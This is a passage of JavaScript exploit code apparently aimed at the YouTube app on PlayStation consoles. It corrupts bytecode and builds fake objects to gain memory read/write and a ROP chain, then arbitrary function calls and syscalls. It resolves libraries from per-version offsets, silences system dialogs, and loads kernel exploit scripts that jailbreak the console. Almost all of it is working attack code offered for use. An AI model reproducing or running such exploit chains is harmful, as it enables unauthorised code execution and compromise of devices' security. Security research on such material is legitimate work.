        
        rop_chain = create_fakeobj(fake_rop_chain_obj);
        fake_bc = create_fakeobj(fake_bc_obj);
        fake_frame = create_fakeobj(fake_frame_obj);
        return_value_buf = create_fakeobj(fake_return_value_obj);
        
        const bytecode_addr = get_bytecode_addr();
        bc_start = bytecode_addr + 0x36n;
        write64(bc_start, 0xAB0025n);
        
        const stack_addr = addrof(pwn(1)) + 0x1n;
        await log("Stack leak @ " + toHex(stack_addr));
        const text_leak = read64(stack_addr + 0x8n);
        await log("Text leak @ " + toHex(text_leak));
        
        const cbn = get_cobalt_buildnumber();
        
        if (cbn === "305777") {
            Y2_VERSION = "01.000.003 (min fw 4.03)";
            await log("Youtube " + Y2_VERSION + " detected");
            Y2_OFFSET = Y2_OFFSET_403;
            ROP = ROP_403;
            eboot_base = read64(stack_addr + 0x8n) - Y2_OFFSET.EBOOT_LEAK;
            await log("eboot_base @ " + toHex(eboot_base));
            libc_base = read64(eboot_base + Y2_OFFSET.LIBC_LEAK1) - Y2_OFFSET.LIBC_LEAK2;
            await log("libc_base @ " + toHex(libc_base));
        } else if (cbn === "18441022") {
            Y2_VERSION = "01.000.030 (min fw 12.20)";
            await log("Youtube " + Y2_VERSION + " detected");
            Y2_OFFSET = Y2_OFFSET_1220;
            ROP = ROP_1220;
            libcobalt_base = read64(stack_addr + 0x8n) - Y2_OFFSET.LIBCOBALT_LEAK;
            await log("libcobalt_base @ " + toHex(libcobalt_base));
            libstarboard_base = read64(libcobalt_base + Y2_OFFSET.LIBSTARBOARD_LEAK1) - Y2_OFFSET.LIBSTARBOARD_LEAK2;
            await log("libstarboard_base @ " + toHex(libstarboard_base));
            libc_base = read64(libstarboard_base + Y2_OFFSET.LIBC_LEAK1) - Y2_OFFSET.LIBC_LEAK2;
            await log("libc_base @ " + toHex(libc_base));
        } else if (cbn === "05730512") {
            Y2_VERSION = "01.009.202 (min fw 13.20)";
            await log("Youtube " + Y2_VERSION + " detected");
            Y2_OFFSET = Y2_OFFSET_1320;
            ROP = ROP_1320;
            libcobalt_base = read64(stack_addr + 0x8n) - Y2_OFFSET.LIBCOBALT_LEAK;
            await log("libcobalt_base @ " + toHex(libcobalt_base));
            libstarboard_base = read64(libcobalt_base + Y2_OFFSET.LIBSTARBOARD_LEAK1) - Y2_OFFSET.LIBSTARBOARD_LEAK2;
            await log("libstarboard_base @ " + toHex(libstarboard_base));
            libc_base = read64(libstarboard_base + Y2_OFFSET.LIBC_LEAK1) - Y2_OFFSET.LIBC_LEAK2;
            await log("libc_base @ " + toHex(libc_base));
        } else if (cbn === "06170617") {
            Y2_VERSION = "01.009.253 (min fw 13.40)";
            await log("Youtube " + Y2_VERSION + " detected");
            Y2_OFFSET = Y2_OFFSET_1340;
            ROP = ROP_1340;
            libcobalt_base = read64(stack_addr + 0x8n) - Y2_OFFSET.LIBCOBALT_LEAK;
            await log("libcobalt_base @ " + toHex(libcobalt_base));
            libstarboard_base = read64(libcobalt_base + Y2_OFFSET.LIBSTARBOARD_LEAK1) - Y2_OFFSET.LIBSTARBOARD_LEAK2;
            await log("libstarboard_base @ " + toHex(libstarboard_base));
            libc_base = read64(libstarboard_base + Y2_OFFSET.LIBC_LEAK1) - Y2_OFFSET.LIBC_LEAK2;
            await log("libc_base @ " + toHex(libc_base));
        } else {
            throw new Error("UNSUPPORTED YOUTUBE VERSION");
        }
        
        const rop_chain_addr = get_backing_store(rop_chain);
        await log("ROP chain @ " + toHex(rop_chain_addr));
        fake_bc[0] = 0xABn;
        const fake_bc_addr = get_backing_store(fake_bc);
        const fake_frame_backing = get_backing_store(fake_frame);
        write64(fake_frame_backing + 0x21n, fake_bc_addr);
        return_value_addr = get_backing_store(return_value_buf);
        const fake_frame_addr = addrof(fake_frame);
        write64(fake_frame_addr + 0x9n, ROP.pop_rsp);
        write64(fake_frame_addr + 0x9n + Y2_OFFSET.RSP_OFFSET, rop_chain_addr);
        await log("fake_frame_addr @ " + toHex(fake_frame_addr));
        
        call_rop = function(address, rax = 0x0n, arg1 = 0x0n, arg2 = 0x0n, arg3 = 0x0n, arg4 = 0x0n, arg5 = 0x0n, arg6 = 0x0n) {
            let rop_i = 0;
            rop_chain[rop_i++] = ROP.pop_rax;
            rop_chain[rop_i++] = rax;
            rop_chain[rop_i++] = ROP.pop_rdi;
            rop_chain[rop_i++] = arg1;
            rop_chain[rop_i++] = ROP.pop_rsi;
            rop_chain[rop_i++] = arg2;
            rop_chain[rop_i++] = ROP.pop_rdx;
            rop_chain[rop_i++] = arg3;
            rop_chain[rop_i++] = ROP.pop_rcx;
            rop_chain[rop_i++] = arg4;
            rop_chain[rop_i++] = ROP.pop_r8;
            rop_chain[rop_i++] = arg5;
            rop_chain[rop_i++] = ROP.pop_r9;
            rop_chain[rop_i++] = arg6;
            rop_chain[rop_i++] = address;
            rop_chain[rop_i++] = ROP.pop_rdi;
            rop_chain[rop_i++] = return_value_addr;
            rop_chain[rop_i++] = ROP.mov_qword_rdi_rax;
            rop_chain[rop_i++] = ROP.mov_rax_0x200000000;
            rop_chain[rop_i++] = ROP.pop_rbp;
            rop_chain[rop_i++] = saved_fp;
            rop_chain[rop_i++] = ROP.mov_rsp_rbp;
            return pwn(fake_frame);
        }
        
        call = function(address, arg1 = 0x0n, arg2 = 0x0n, arg3 = 0x0n, arg4 = 0x0n, arg5 = 0x0n, arg6 = 0x0n) {
            const bc_start = get_bytecode_addr() + 0x36n;
            write64(bc_start, 0xAB0025n);
            saved_fp = addrof(call_rop(address, 0x0n, arg1, arg2, arg3, arg4, arg5, arg6)) + 0x1n;
            write64(bc_start, 0xAB00260325n);
            call_rop(address, 0x0n, arg1, arg2, arg3, arg4, arg5, arg6);
            return return_value_buf[0];
        }
        
        await log("ROP test, should see 0x0000000200000000");
        rop_test = call(ROP.mov_rax_0x200000000);
        await log(toHex(rop_test));
        if (rop_test !== 0x200000000n) {
            await log("ERROR: ROP test failed");
            throw new Error("ROP test failed");
        }
        
        const sceKernelGetModuleInfoFromAddr_addr = read64(Y2_OFFSET.sceKernelGetModuleInfoFromAddr);
        const gettimeofday_addr = read64(Y2_OFFSET.gettimeofday);
        const mod_info = malloc(0x300);
        const SEGMENTS_OFFSET = 0x160n;
        ret = call(sceKernelGetModuleInfoFromAddr_addr, gettimeofday_addr, 0x1n, mod_info);
        if (ret !== 0x0n) {
            await log("ERROR: sceKernelGetModuleInfoFromAddr failed: " + toHex(ret));
            throw new Error("sceKernelGetModuleInfoFromAddr failed");
        }
        libkernel_base = read64(mod_info + SEGMENTS_OFFSET);
        syscall_wrapper = gettimeofday_addr + 0x7n;
        
        syscall = function(syscall_num, arg1 = 0x0n, arg2 = 0x0n, arg3 = 0x0n, arg4 = 0x0n, arg5 = 0x0n, arg6 = 0x0n) {
            if(syscall_num === undefined) throw new Error("ERROR: syscall not defined");
            const bc_start = get_bytecode_addr() + 0x36n;
            write64(bc_start, 0xAB0025n);
            saved_fp = addrof(call_rop(syscall_wrapper, syscall_num, arg1, arg2, arg3, arg4, arg5, arg6)) + 0x1n;
            write64(bc_start, 0xAB00260325n);
            call_rop(syscall_wrapper, syscall_num, arg1, arg2, arg3, arg4, arg5, arg6);
            return return_value_buf[0];
        }
        
        libc_strerror = Y2_OFFSET.libc_strerror;
        libc_error = Y2_OFFSET.libc_error;
        Thrd_create = Y2_OFFSET.Thrd_create;
        Thrd_join = Y2_OFFSET.Thrd_join;
        await load_localscript('misc.js');

        window.original_send_notification = window.send_notification;
        window.send_notification = function(text) {
            let isSystemNotify = false;
            if (typeof text === 'string') {
                const lowerText = text.toLowerCase();
                if (lowerText.includes("[error]") || lowerText.includes("[-]") || 
                    lowerText.includes("error") || lowerText.includes("failed") || 
                    lowerText.includes("exception") || lowerText.includes("lapse") || 
                    lowerText.includes("jailbroken") || lowerText.includes("exploit")) {
                    isSystemNotify = true;
                }
            }
            if (isSystemNotify && typeof window.original_send_notification === 'function') {
                window.original_send_notification(text);
            }
            if (typeof window.uiLog === 'function') {
                window.uiLog(text, isSystemNotify ? "error" : "info");
            }
        };

        if (Y2_OFFSET === Y2_OFFSET_403) {
            await log("Disabling PSN dialog and YouTube splash...");
            const window_addr = addrof(window);
            const wrapper_private_addr = read64(window_addr + 0x20n);
            const isolate_addr = read64(wrapper_private_addr + 0x8n);
            const splash_screen_dom_window_addr = read64(wrapper_private_addr + 0x10n);
            const navigator_addr = read64(splash_screen_dom_window_addr + 0xC0n);
            const maybe_freeze_callback_addr = read64(navigator_addr + 0xB0n);
            const browser_module_addr = read64(maybe_freeze_callback_addr + 0x30n);
            const main_web_module_addr = read64(browser_module_addr + 0x678n);
            const main_web_module_impl_addr = read64(main_web_module_addr + 0x18n);
            const main_dom_window_addr = read64(main_web_module_impl_addr + 0x230n);
            const splash_screen_addr = read64(browser_module_addr + 0x898n);
            const splash_screen_web_module_addr = read64(splash_screen_addr + 0x20n);
            const splash_screen_web_module_impl_addr = read64(splash_screen_web_module_addr + 0x18n);
            await log("Disabling YouTube splash screen...");
            const main_web_module_generation_addr = browser_module_addr + 0xB08n;
            write32(main_web_module_generation_addr, 0xFFFFFFFFn);
            await log("YT splash disabled!");
            await log("Disabling PSN popup...");
            call(read64(Y2_OFFSET.sceMsgDialogTerminate));
            const on_error_retry_timer_addr = browser_module_addr + 0x960n;
            const is_running_addr = on_error_retry_timer_addr + 0x60n;
            write8(is_running_addr, 0x1n);
            await log("PSN popup disabled!");
        } else {
            await log("Disabling PSN and no internet popup...");
            const sceMsgDialogTerminate   = read64(Y2_OFFSET.sceMsgDialogTerminate);
            const sceErrorDialogTerminate = read64(Y2_OFFSET.sceErrorDialogTerminate);
            const timespec = malloc(0x10);
            write64(timespec,      0n);
            write64(timespec + 8n, 1000000n);
            while (call(sceMsgDialogTerminate) !== 0n) {
                call(sceErrorDialogTerminate);
                syscall(SYSCALL.nanosleep, timespec);
            }
            await log("Popup disabled!");
        }
        
        FW_VERSION = get_fwversion();
        TITLE_ID = get_title_id();
        send_notification("FW : " + FW_VERSION + "\nTitle ID : " + TITLE_ID + "\nAppVer : " + Y2_VERSION);
        await log("FW detected : " + FW_VERSION);
        await log("Title ID detected : " + TITLE_ID);
        await log("AppVer detected : " + Y2_VERSION);
        await log("libkernel_base @ " + toHex(libkernel_base));
        
        await load_localscript('kernel.js');
        await load_localscript('aioshellcode.js');
        
        await load_localscript('lapse.js');
        await load_localscript('relapse.js');
        await load_localscript('update.js');
        await load_localscript('autoload.js');
        if (typeof window.updateProgress === 'function') {
            window.updateProgress(20, "Running kernel exploit...");
        }
        
        let exploit_success = false;
        const relapse_supported = compare_version(FW_VERSION, "7.00") >= 0 &&
                                  compare_version(FW_VERSION, "13.60") <= 0 &&
                                  FW_VERSION !== "9.05";
        if (relapse_supported) {
            exploit_success = await start_relapse();
        } else if (compare_version(FW_VERSION, "10.01") <= 0) {
            exploit_success = await start_lapse();
        } else {
            send_notification("[ERROR] Unsupported fw: " + FW_VERSION);
            await kill_youtube(5000);
            return;
        }
        if (!exploit_success) {
            await kill_youtube(5000);
            return;
        }
        if (typeof window.updateProgress === 'function') {
            window.updateProgress(50, "Kernel exploit finished.");
        }
        if (!is_jailbroken()) {
            send_notification("[ERROR] Jailbreak failed");
            await kill_youtube(5000);
            return;
        }
        await start_update();
        await start_autoload();
        if (typeof window.updateProgress === 'function') {
            window.updateProgress(100, "Autoload finished.");
        }
    } catch (e) {
        if (typeof window.hideUI === 'function') window.hideUI();
        await log('EXCEPTION: ' + e.message);
        await log(e.stack);
        await kill_youtube();
    }
})();
